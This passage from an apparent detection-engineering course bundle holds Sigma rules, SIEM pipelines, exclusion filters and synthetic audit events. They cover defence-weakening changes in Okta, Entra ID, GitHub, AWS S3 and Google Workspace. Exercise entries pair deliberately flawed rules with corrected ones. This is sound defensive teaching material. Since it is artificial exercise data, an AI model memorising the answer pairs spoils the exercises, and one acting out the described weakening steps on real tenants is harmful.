`}],"sources/okta":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Okta policy or policy rule modified or deleted`,rule:`title: Okta policy or policy rule modified or deleted
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - policy.lifecycle.update
      - policy.lifecycle.delete
      - policy.rule.update
      - policy.rule.delete
  condition: selection
level: medium
`,pipelines:[{yaml:`name: Okta in Elastic
priority: 100
transformations:
  - id: okta_ecs
    type: field_name_mapping
    mapping:
      eventType: event.action
      actor.alternateId: okta.actor.alternate_id
      outcome.result: okta.outcome.result
      client.ipAddress: source.ip
      transaction.detail.requestApiTokenId: okta.transaction.detail.request_api_token_id
postprocessing:
  - id: okta_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-okta.system-*'
`,target:`esql`}],filters:[],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker turns off the MFA rule in the admin console policy", "eventType": "policy.rule.deactivate", "actor": {"alternateId": "it-admin@example.com"}, "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": true, "_note": "An attacker deactivates the whole global session policy", "eventType": "policy.lifecycle.deactivate", "actor": {"alternateId": "it-admin@example.com"}, "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": true, "_note": "An admin edits a policy rule by hand", "eventType": "policy.rule.update", "actor": {"alternateId": "jane.doe@example.com"}, "client": {"ipAddress": "198.51.100.10"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": false, "_note": "Alice signs in", "eventType": "user.session.start", "actor": {"alternateId": "alice@example.com"}, "client": {"ipAddress": "198.51.100.42"}, "outcome": {"result": "SUCCESS"}}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Okta policy or policy rule weakened`,rule:`title: Okta policy or policy rule weakened
id: 854a77ed-ae14-4a92-a01a-da08de407e08
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - policy.lifecycle.update
      - policy.lifecycle.deactivate
      - policy.lifecycle.delete
      - policy.rule.update
      - policy.rule.deactivate
      - policy.rule.delete
  condition: selection
level: medium
`,pipelines:[],filters:[`title: Policy changes made by Terraform
logsource:
  product: okta
  service: okta
filter:
  rules:
    - 854a77ed-ae14-4a92-a01a-da08de407e08 # Okta policy or policy rule weakened
  terraform:
    actor.alternateId: svc-terraform@example.com
    transaction.detail.requestApiTokenId: 00T1a2b3c4d5e6f7g8h9
  condition: not terraform
`],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker turns off the MFA rule in the admin console policy", "eventType": "policy.rule.deactivate", "actor": {"alternateId": "it-admin@example.com"}, "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": true, "_note": "An attacker deactivates the whole global session policy", "eventType": "policy.lifecycle.deactivate", "actor": {"alternateId": "it-admin@example.com"}, "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": false, "_note": "Terraform updates a policy rule with its API token", "eventType": "policy.rule.update", "actor": {"alternateId": "svc-terraform@example.com"}, "client": {"ipAddress": "198.51.100.7"}, "outcome": {"result": "SUCCESS"}, "transaction": {"detail": {"requestApiTokenId": "00T1a2b3c4d5e6f7g8h9"}}},
  {"_expect": true, "_note": "Someone signs in to the console as the Terraform account and deletes a rule", "eventType": "policy.rule.delete", "actor": {"alternateId": "svc-terraform@example.com"}, "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": false, "_note": "Alice signs in", "eventType": "user.session.start", "actor": {"alternateId": "alice@example.com"}, "client": {"ipAddress": "198.51.100.42"}, "outcome": {"result": "SUCCESS"}}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Okta log stream or event hook stopped`,rule:`title: Okta log stream or event hook stopped
id: 99987945-a097-4ef0-96e2-50cbe12ac1b3
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - system.log_stream.lifecycle.deactivate
      - system.log_stream.lifecycle.delete
      - event_hook.deactivated
      - event_hook.deleted
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker deletes the EventBridge log stream", "eventType": "system.log_stream.lifecycle.delete", "actor": {"alternateId": "it-admin@example.com"}, "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": true, "_note": "An admin turns off the event hook that feeds the SOAR", "eventType": "event_hook.deactivated", "actor": {"alternateId": "jane.doe@example.com"}, "client": {"ipAddress": "198.51.100.10"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": false, "_note": "An admin creates a new log stream", "eventType": "system.log_stream.lifecycle.create", "actor": {"alternateId": "jane.doe@example.com"}, "client": {"ipAddress": "198.51.100.10"}, "outcome": {"result": "SUCCESS"}}
]
`}],"sources/entra-id":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`CA policy updated`,rule:`title: CA policy updated
logsource:
  product: azure
  service: auditlogs
detection:
  selection:
    properties.message: Update conditional access policy
  condition: selection
level: medium
`,pipelines:[{yaml:`name: Entra ID tables in Sentinel
priority: 100
postprocessing:
  - id: auditlogs_table
    type: replace
    pattern: '^'
    replacement: "AuditLogs\\n| where "
    rule_conditions:
      - type: logsource
        service: auditlogs
  - id: signinlogs_table
    type: replace
    pattern: '^'
    replacement: "SigninLogs\\n| where "
    rule_conditions:
      - type: logsource
        service: signinlogs
`,target:`kusto`},{yaml:`name: Entra ID in Elastic
priority: 100
transformations:
  - id: auditlogs_ecs
    type: field_name_mapping
    mapping:
      OperationName: azure.auditlogs.operation_name
      InitiatedBy.app.servicePrincipalId: azure.auditlogs.properties.initiated_by.app.servicePrincipalId
    rule_conditions:
      - type: logsource
        service: auditlogs
  - id: signinlogs_ecs
    type: field_name_mapping
    mapping:
      UserPrincipalName: azure.signinlogs.properties.user_principal_name
    rule_conditions:
      - type: logsource
        service: signinlogs
postprocessing:
  - id: auditlogs_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-azure.auditlogs-*'
    rule_conditions:
      - type: logsource
        service: auditlogs
  - id: signinlogs_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-azure.signinlogs-*'
    rule_conditions:
      - type: logsource
        service: signinlogs
`,target:`esql`}],filters:[],targets:[`kusto`,`splunk`,`esql`],events:`[
  {"_expect": true, "_note": "An attacker excludes their account from the MFA policy", "OperationName": "Update conditional access policy", "Category": "Policy", "InitiatedBy": {"user": {"userPrincipalName": "it-admin@contoso.com", "ipAddress": "203.0.113.24"}}, "Result": "success"},
  {"_expect": true, "_note": "An attacker deletes the policy that blocks device code flow", "OperationName": "Delete conditional access policy", "Category": "Policy", "InitiatedBy": {"user": {"userPrincipalName": "it-admin@contoso.com", "ipAddress": "203.0.113.24"}}, "Result": "success"},
  {"_expect": true, "_note": "An attacker adds their VPN exit to a trusted named location", "OperationName": "Update named location", "Category": "Policy", "InitiatedBy": {"user": {"userPrincipalName": "it-admin@contoso.com", "ipAddress": "203.0.113.24"}}, "Result": "success"},
  {"_expect": false, "_note": "A helpdesk agent resets a password", "OperationName": "Reset user password", "Category": "UserManagement", "InitiatedBy": {"user": {"userPrincipalName": "helpdesk1@contoso.com", "ipAddress": "198.51.100.10"}}, "Result": "success"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Conditional Access policy or security defaults changed`,rule:`title: Conditional Access policy or security defaults changed
id: 3b0f6f2e-8f2c-4a51-9d0e-6c2a1e7d4b90
logsource:
  product: azure
  service: auditlogs
detection:
  selection:
    OperationName:
      - Add conditional access policy
      - Update conditional access policy
      - Delete conditional access policy
      - Add named location
      - Update named location
      - Delete named location
      - Update security defaults
  condition: selection
level: medium
`,pipelines:[],filters:[`title: Conditional Access changes made by Terraform
logsource:
  product: azure
  service: auditlogs
filter:
  rules:
    - 3b0f6f2e-8f2c-4a51-9d0e-6c2a1e7d4b90 # Conditional Access policy or security defaults changed
  ca_terraform:
    InitiatedBy.app.servicePrincipalId: 6f1c2d3e-4a5b-4c6d-8e7f-90a1b2c3d4e5
  condition: not ca_terraform
`],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker excludes their account from the MFA policy", "OperationName": "Update conditional access policy", "Category": "Policy", "InitiatedBy": {"user": {"userPrincipalName": "it-admin@contoso.com", "ipAddress": "203.0.113.24"}}, "Result": "success"},
  {"_expect": true, "_note": "An attacker deletes the policy that blocks device code flow", "OperationName": "Delete conditional access policy", "Category": "Policy", "InitiatedBy": {"user": {"userPrincipalName": "it-admin@contoso.com", "ipAddress": "203.0.113.24"}}, "Result": "success"},
  {"_expect": true, "_note": "An attacker adds their VPN exit to a trusted named location", "OperationName": "Update named location", "Category": "Policy", "InitiatedBy": {"user": {"userPrincipalName": "it-admin@contoso.com", "ipAddress": "203.0.113.24"}}, "Result": "success"},
  {"_expect": false, "_note": "Terraform applies a reviewed policy change", "OperationName": "Update conditional access policy", "Category": "Policy", "InitiatedBy": {"app": {"displayName": "ca-terraform", "servicePrincipalId": "6f1c2d3e-4a5b-4c6d-8e7f-90a1b2c3d4e5"}}, "Result": "success"},
  {"_expect": false, "_note": "A helpdesk agent resets a password", "OperationName": "Reset user password", "Category": "UserManagement", "InitiatedBy": {"user": {"userPrincipalName": "helpdesk1@contoso.com", "ipAddress": "198.51.100.10"}}, "Result": "success"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Emergency access account sign-in`,rule:`title: Emergency access account sign-in
id: 7c2e1d4a-5b6f-4e3a-8d9c-0a1b2c3d4e5f
logsource:
  product: azure
  service: signinlogs
detection:
  selection:
    UserPrincipalName|startswith:
      - bg-admin1@
      - bg-admin2@
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`kusto`,`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "Someone signs in with the first break-glass account", "UserPrincipalName": "bg-admin1@contoso.onmicrosoft.com", "ResultType": "0", "IPAddress": "203.0.113.50", "AppDisplayName": "Azure Portal"},
  {"_expect": true, "_note": "A failed attempt on the second account still alerts", "UserPrincipalName": "bg-admin2@contoso.onmicrosoft.com", "ResultType": "50126", "IPAddress": "203.0.113.50", "AppDisplayName": "Azure Portal"},
  {"_expect": false, "_note": "A normal admin signs in", "UserPrincipalName": "jane.doe@contoso.com", "ResultType": "0", "IPAddress": "198.51.100.42", "AppDisplayName": "Azure Portal"}
]
`}],"sources/okta-hardening":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`blocked-and-allowed-requests`,text:`Blocked and allowed requests`},title:`Attacker address allowed by Okta`,rule:`title: Attacker address allowed by Okta
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - security.threat.detected
      - security.threat.ioc.detect
      - security.request.blocked
    outcome.result: SUCCESS
  condition: selection
level: medium
`,pipelines:[{yaml:`name: Okta in Elastic
priority: 100
transformations:
  - id: okta_ecs
    type: field_name_mapping
    mapping:
      eventType: event.action
      outcome.result: okta.outcome.result
postprocessing:
  - id: okta_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-okta.system-*'
`,target:`esql`}],filters:[],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A high-threat address gets through, as ThreatInsight only logs", "eventType": "security.threat.detected", "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "ALLOW"}},
  {"_expect": true, "_note": "A known attacker address gets through, as IoC Protection is off", "eventType": "security.threat.ioc.detect", "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "ALLOW"}},
  {"_expect": false, "_note": "A network zone blocks a proxy", "eventType": "security.request.blocked", "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS", "reason": "NETWORK_ZONE_BLOCKLIST"}},
  {"_expect": false, "_note": "ThreatInsight refuses a request", "eventType": "security.threat.detected", "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "DENY"}}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!0,fails:[],section:{id:`blocked-and-allowed-requests`,text:`Blocked and allowed requests`},title:`Attacker address allowed by Okta`,rule:`title: Attacker address allowed by Okta
id: 3f1b8c57-6e0d-4a92-b7c4-5d2a9e60f814
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - security.threat.detected
      - security.threat.ioc.detect
    outcome.result: ALLOW
  condition: selection
level: medium
`,pipelines:[{yaml:`name: Okta in Elastic
priority: 100
transformations:
  - id: okta_ecs
    type: field_name_mapping
    mapping:
      eventType: event.action
      outcome.result: okta.outcome.result
postprocessing:
  - id: okta_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-okta.system-*'
`,target:`esql`}],filters:[],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A high-threat address gets through, as ThreatInsight only logs", "eventType": "security.threat.detected", "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "ALLOW"}},
  {"_expect": true, "_note": "A known attacker address gets through, as IoC Protection is off", "eventType": "security.threat.ioc.detect", "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "ALLOW"}},
  {"_expect": false, "_note": "A network zone blocks a proxy", "eventType": "security.request.blocked", "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS", "reason": "NETWORK_ZONE_BLOCKLIST"}},
  {"_expect": false, "_note": "ThreatInsight refuses a request", "eventType": "security.threat.detected", "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "DENY"}}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`changes-to-the-settings`,text:`Changes to the settings`},title:`Okta protection setting changed`,rule:`title: Okta protection setting changed
id: 8a5e2d90-1c74-4b3f-9e06-b2f7d4c1a368
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - security.protected_action.settings.update
      - security.threat.configuration.update
      - security.ioc_protection.status.update
      - security.session_protection.status.update
  condition: selection
level: high
`,pipelines:[{yaml:`name: Okta in Elastic
priority: 100
transformations:
  - id: okta_ecs
    type: field_name_mapping
    mapping:
      eventType: event.action
      outcome.result: okta.outcome.result
postprocessing:
  - id: okta_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-okta.system-*'
`,target:`esql`}],filters:[],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker turns off a protected action", "eventType": "security.protected_action.settings.update", "actor": {"alternateId": "it-admin@example.com"}, "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": true, "_note": "An attacker changes the ThreatInsight configuration", "eventType": "security.threat.configuration.update", "actor": {"alternateId": "it-admin@example.com"}, "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "SUCCESS"}},
  {"_expect": false, "_note": "An admin confirms a protected action", "eventType": "security.protected_action.attempt", "actor": {"alternateId": "jane.doe@example.com"}, "client": {"ipAddress": "203.0.113.24"}, "outcome": {"result": "ALLOW"}}
]
`}],"sources/github":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`GitHub push protection disabled`,rule:`title: GitHub push protection disabled
logsource:
  product: github
  service: audit
detection:
  selection:
    action:
      - business_secret_scanning_custom_pattern_push_protection.disabled
      - business_secret_scanning_push_protection.disable
      - business_secret_scanning_push_protection.disabled_for_new_repos
      - org.secret_scanning_custom_pattern_push_protection_disabled
      - org.secret_scanning_push_protection_disable
      - org.secret_scanning_push_protection_new_repos_disable
      - repository_secret_scanning_custom_pattern_push_protection.disabled
  condition: selection
level: high
`,pipelines:[{yaml:`name: GitHub in Elastic
priority: 100
transformations:
  - id: github_ecs
    type: field_name_mapping
    mapping:
      action: event.action
      actor: user.name
      actor_is_bot: github.actor_is_bot
      repo: github.repo
      actor_ip: github.actor_ip
postprocessing:
  - id: github_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-github.audit-*'
`,target:`esql`}],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A repository admin turns off push protection on the payments service", "action": "repository_secret_scanning_push_protection.disable", "actor": "dev-lead", "actor_is_bot": false, "repo": "contoso/payments-api", "actor_ip": "203.0.113.24"},
  {"_expect": true, "_note": "An org owner adds a team to the push protection bypass list", "action": "org_secret_scanning_push_protection_bypass_list.add", "actor": "it-admin", "actor_is_bot": false, "org": "contoso", "actor_ip": "203.0.113.24"},
  {"_expect": true, "_note": "An org owner turns push protection off for the organisation", "action": "org.secret_scanning_push_protection_disable", "actor": "jane-doe", "actor_is_bot": false, "org": "contoso", "actor_ip": "198.51.100.10"},
  {"_expect": false, "_note": "A developer clones a repository", "action": "git.clone", "actor": "alice", "actor_is_bot": false, "repo": "contoso/web", "actor_ip": "198.51.100.42"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`GitHub push protection weakened`,rule:`title: GitHub push protection weakened
id: 3f7d2a8e-5b1c-4e9a-9c61-2d4b8f0a7e15
logsource:
  product: github
  service: audit
detection:
  selection:
    action:
      - business_secret_scanning_custom_pattern_push_protection.disabled
      - business_secret_scanning_push_protection.disable
      - business_secret_scanning_push_protection.disabled_for_new_repos
      - org.secret_scanning_custom_pattern_push_protection_disabled
      - org.secret_scanning_push_protection_disable
      - org.secret_scanning_push_protection_new_repos_disable
      - repository_secret_scanning_custom_pattern_push_protection.disabled
      - repository_secret_scanning_push_protection.disable
      - org_secret_scanning_push_protection_bypass_list.add
      - repository_secret_scanning_push_protection_bypass_list.add
  condition: selection
level: high
`,pipelines:[],filters:[`title: Push protection changes made by the platform team's GitHub App
logsource:
  product: github
  service: audit
filter:
  rules:
    - 3f7d2a8e-5b1c-4e9a-9c61-2d4b8f0a7e15 # GitHub push protection weakened
  platform_app:
    actor: contoso-platform[bot]
    actor_is_bot: true
  condition: not platform_app
`],targets:[`splunk`,`esql`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A repository admin turns off push protection on the payments service", "action": "repository_secret_scanning_push_protection.disable", "actor": "dev-lead", "actor_is_bot": false, "repo": "contoso/payments-api", "actor_ip": "203.0.113.24"},
  {"_expect": true, "_note": "An org owner adds a team to the push protection bypass list", "action": "org_secret_scanning_push_protection_bypass_list.add", "actor": "it-admin", "actor_is_bot": false, "org": "contoso", "actor_ip": "203.0.113.24"},
  {"_expect": false, "_note": "The platform team's GitHub App turns push protection off on an archived repository", "action": "repository_secret_scanning_push_protection.disable", "actor": "contoso-platform[bot]", "actor_is_bot": true, "repo": "contoso/legacy-site"},
  {"_expect": true, "_note": "A user named contoso-platform-bot does the same by hand", "action": "repository_secret_scanning_push_protection.disable", "actor": "contoso-platform-bot", "actor_is_bot": false, "repo": "contoso/payments-api", "actor_ip": "203.0.113.24"},
  {"_expect": false, "_note": "A developer clones a repository", "action": "git.clone", "actor": "alice", "actor_is_bot": false, "repo": "contoso/web", "actor_ip": "198.51.100.42"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`GitHub audit log stream changed or deleted`,rule:`title: GitHub audit log stream changed or deleted
id: 8c2e4b91-7a3d-4f06-b5e8-1d9c6a2f4b73
logsource:
  product: github
  service: audit
detection:
  selection:
    action:
      - audit_log_streaming.update
      - audit_log_streaming.destroy
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An enterprise owner deletes the Splunk stream", "action": "audit_log_streaming.destroy", "actor": "it-admin", "actor_is_bot": false, "actor_ip": "203.0.113.24"},
  {"_expect": true, "_note": "An enterprise owner pauses the Event Hubs stream", "action": "audit_log_streaming.update", "actor": "jane-doe", "actor_is_bot": false, "actor_ip": "198.51.100.10"},
  {"_expect": false, "_note": "An owner runs the endpoint check", "action": "audit_log_streaming.check", "actor": "jane-doe", "actor_is_bot": false, "actor_ip": "198.51.100.10"}
]
`}],"sources/aws":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`AWS bucket Block Public Access weakened`,rule:`title: AWS bucket Block Public Access weakened
logsource:
  product: aws
  service: cloudtrail
detection:
  selection:
    eventSource: s3.amazonaws.com
    eventName: PutBucketPublicAccessBlock
  weaken:
    - requestParameters.PublicAccessBlockConfiguration.BlockPublicAcls: false
    - requestParameters.PublicAccessBlockConfiguration.IgnorePublicAcls: false
    - requestParameters.PublicAccessBlockConfiguration.BlockPublicPolicy: false
    - requestParameters.PublicAccessBlockConfiguration.RestrictPublicBuckets: false
  condition: selection and weaken
level: medium
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker allows public policies on one bucket", "eventSource": "s3.amazonaws.com", "eventName": "PutBucketPublicAccessBlock", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/alice"}, "sourceIPAddress": "203.0.113.24", "requestParameters": {"bucketName": "contoso-backups", "PublicAccessBlockConfiguration": {"BlockPublicAcls": true, "IgnorePublicAcls": true, "BlockPublicPolicy": false, "RestrictPublicBuckets": false}}},
  {"_expect": true, "_note": "An attacker removes the bucket's Block Public Access setting entirely", "eventSource": "s3.amazonaws.com", "eventName": "DeleteBucketPublicAccessBlock", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/alice"}, "sourceIPAddress": "203.0.113.24", "requestParameters": {"bucketName": "contoso-backups"}},
  {"_expect": true, "_note": "An attacker turns off Block Public Access for the whole account", "eventSource": "s3.amazonaws.com", "eventName": "PutAccountPublicAccessBlock", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/alice"}, "sourceIPAddress": "203.0.113.24", "requestParameters": {"PublicAccessBlockConfiguration": {"BlockPublicAcls": false, "IgnorePublicAcls": false, "BlockPublicPolicy": false, "RestrictPublicBuckets": false}}},
  {"_expect": false, "_note": "An engineer turns all four settings on for a new bucket", "eventSource": "s3.amazonaws.com", "eventName": "PutBucketPublicAccessBlock", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/platform-admin/jane.doe"}, "sourceIPAddress": "198.51.100.10", "requestParameters": {"bucketName": "contoso-reports", "PublicAccessBlockConfiguration": {"BlockPublicAcls": true, "IgnorePublicAcls": true, "BlockPublicPolicy": true, "RestrictPublicBuckets": true}}}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`AWS S3 Block Public Access weakened or removed`,rule:`title: AWS S3 Block Public Access weakened or removed
id: 3f0c2a8e-6b1d-4c57-9a2e-8d4b7e1f5a90
logsource:
  product: aws
  service: cloudtrail
detection:
  put:
    eventSource: s3.amazonaws.com
    eventName:
      - PutBucketPublicAccessBlock
      - PutAccountPublicAccessBlock
  weaken:
    - requestParameters.PublicAccessBlockConfiguration.BlockPublicAcls: false
    - requestParameters.PublicAccessBlockConfiguration.IgnorePublicAcls: false
    - requestParameters.PublicAccessBlockConfiguration.BlockPublicPolicy: false
    - requestParameters.PublicAccessBlockConfiguration.RestrictPublicBuckets: false
  delete:
    eventSource: s3.amazonaws.com
    eventName:
      - DeleteBucketPublicAccessBlock
      - DeleteAccountPublicAccessBlock
  failed:
    errorCode|exists: true
  condition: ((put and weaken) or delete) and not failed
level: high
`,pipelines:[],filters:[`title: Block Public Access changes made by Terraform
logsource:
  product: aws
  service: cloudtrail
filter:
  rules:
    - 3f0c2a8e-6b1d-4c57-9a2e-8d4b7e1f5a90 # AWS S3 Block Public Access weakened or removed
  terraform:
    userIdentity.sessionContext.sessionIssuer.arn: arn:aws:iam::111122223333:role/terraform-deploy
    requestParameters.bucketName|startswith: public-assets-
  condition: not terraform
`],targets:[`splunk`,`esql`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker allows public policies on one bucket", "eventSource": "s3.amazonaws.com", "eventName": "PutBucketPublicAccessBlock", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/alice"}, "sourceIPAddress": "203.0.113.24", "requestParameters": {"bucketName": "contoso-backups", "PublicAccessBlockConfiguration": {"BlockPublicAcls": true, "IgnorePublicAcls": true, "BlockPublicPolicy": false, "RestrictPublicBuckets": false}}},
  {"_expect": true, "_note": "An attacker removes the bucket's Block Public Access setting entirely", "eventSource": "s3.amazonaws.com", "eventName": "DeleteBucketPublicAccessBlock", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/alice"}, "sourceIPAddress": "203.0.113.24", "requestParameters": {"bucketName": "contoso-backups"}},
  {"_expect": true, "_note": "An attacker turns off Block Public Access for the whole account", "eventSource": "s3.amazonaws.com", "eventName": "PutAccountPublicAccessBlock", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/alice"}, "sourceIPAddress": "203.0.113.24", "requestParameters": {"PublicAccessBlockConfiguration": {"BlockPublicAcls": false, "IgnorePublicAcls": false, "BlockPublicPolicy": false, "RestrictPublicBuckets": false}}},
  {"_expect": false, "_note": "The same call is denied by an SCP", "eventSource": "s3.amazonaws.com", "eventName": "DeleteAccountPublicAccessBlock", "errorCode": "AccessDenied", "userIdentity": {"type": "IAMUser", "arn": "arn:aws:iam::111122223333:user/alice"}, "sourceIPAddress": "203.0.113.24"},
  {"_expect": false, "_note": "Terraform opens the public website bucket", "eventSource": "s3.amazonaws.com", "eventName": "PutBucketPublicAccessBlock", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/terraform-deploy/ci-run-4812", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/terraform-deploy"}}}, "sourceIPAddress": "198.51.100.7", "requestParameters": {"bucketName": "public-assets-www", "PublicAccessBlockConfiguration": {"BlockPublicAcls": true, "IgnorePublicAcls": true, "BlockPublicPolicy": false, "RestrictPublicBuckets": false}}},
  {"_expect": true, "_note": "Someone uses the Terraform role to open the backups bucket", "eventSource": "s3.amazonaws.com", "eventName": "PutBucketPublicAccessBlock", "userIdentity": {"type": "AssumedRole", "arn": "arn:aws:sts::111122223333:assumed-role/terraform-deploy/ci-run-4813", "sessionContext": {"sessionIssuer": {"arn": "arn:aws:iam::111122223333:role/terraform-deploy"}}}, "sourceIPAddress": "203.0.113.24", "requestParameters": {"bucketName": "contoso-backups", "PublicAccessBlockConfiguration": {"BlockPublicAcls": true, "IgnorePublicAcls": true, "BlockPublicPolicy": false, "RestrictPublicBuckets": false}}}
]
`}],"sources/google-workspace":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`common-rule-failures`,text:`Common rule failures`},title:`Google Workspace user granted admin privileges`,rule:`title: Google Workspace user granted admin privileges
logsource:
  product: gcp
  service: google_workspace.admin
detection:
  selection:
    eventService: admin.googleapis.com
    eventName:
      - GRANT_DELEGATED_ADMIN_PRIVILEGES
      - GRANT_ADMIN_PRIVILEGE
  condition: selection
level: medium
`,pipelines:[{yaml:`name: Google Workspace admin in Elastic
priority: 100
transformations:
  - id: drop_event_service
    type: drop_detection_item
    field_name_conditions:
      - type: include_fields
        fields:
          - eventService
  - id: gws_ecs
    type: field_name_mapping
    mapping:
      eventName: event.action
      role_name: google_workspace.admin.role.name
      actor.email: source.user.email
      ipAddress: source.ip
postprocessing:
  - id: gws_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-google_workspace.admin-*'
`,target:`esql`}],filters:[],targets:[`splunk`,`esql`,`loki`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A phished admin makes a second account super admin", "eventService": "admin.googleapis.com", "eventName": "ASSIGN_ROLE", "role_name": "_SEED_ADMIN_ROLE", "actor": {"email": "it-admin@example.com"}, "ipAddress": "203.0.113.24"},
  {"_expect": true, "_note": "The same admin grants the User Management Admin role", "eventService": "admin.googleapis.com", "eventName": "ASSIGN_ROLE", "role_name": "_USER_MANAGEMENT_ADMIN_ROLE", "actor": {"email": "it-admin@example.com"}, "ipAddress": "203.0.113.24"},
  {"_expect": true, "_note": "An older-style privilege grant", "eventService": "admin.googleapis.com", "eventName": "GRANT_ADMIN_PRIVILEGE", "actor": {"email": "jane.doe@example.com"}, "ipAddress": "198.51.100.10"},
  {"_expect": false, "_note": "An admin renames a group", "eventService": "admin.googleapis.com", "eventName": "CHANGE_GROUP_NAME", "actor": {"email": "jane.doe@example.com"}, "ipAddress": "198.51.100.10"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`how-to-fix-it`,text:`How to fix it`},title:`Google Workspace admin role granted`,rule:`title: Google Workspace admin role granted
id: 3f6f0f5e-8c1d-4b8e-9a43-2d6b7c0e5a11
logsource:
  product: gcp
